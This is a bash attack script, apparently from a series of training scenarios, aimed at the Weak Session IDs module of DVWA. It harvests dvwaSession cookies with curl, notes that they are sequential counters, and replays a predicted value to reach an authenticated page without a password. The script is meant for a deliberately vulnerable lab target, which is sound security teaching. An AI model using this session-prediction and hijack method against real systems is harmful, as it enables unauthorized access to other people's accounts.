#!/usr/bin/env bash
# Scenario 05 — Authentication / Weak Session IDs attack (training target only)
# Set TARGET_IP to your DVWA target address before running.
# Requires an authenticated DVWA session cookie (PHPSESSID) + security=low set
# in the COOKIE var below. Methodology/scaffolding only.
TARGET="http://TARGET_IP"
COOKIE="PHPSESSID=REPLACE_WITH_YOUR_PHPSESSID; security=low"

# 1) Harvest session tokens — hit the weak_id generator repeatedly and
#    capture each dvwaSession value from the Set-Cookie response header.
echo "[*] Harvesting dvwaSession tokens..."
for i in $(seq 1 10); do
  curl -s -i -b "$COOKIE" "$TARGET/vulnerabilities/weak_id/" \
    | grep -i "Set-Cookie: dvwaSession"
done

# 2) Confirm predictability — the harvested values are a simple counter
#    (e.g. 1,2,3,...). The next valid token is therefore guessable.

# 3) Predict & replay — forge the next dvwaSession value and reuse it to
#    reach an authenticated page with no password (session hijack).
NEXT="11"   # predicted next session id
echo "[*] Replaying forged dvwaSession=$NEXT"
curl -s -o /dev/null -w "%{http_code}\n" \
  -b "dvwaSession=$NEXT; $COOKIE" "$TARGET/index.php"
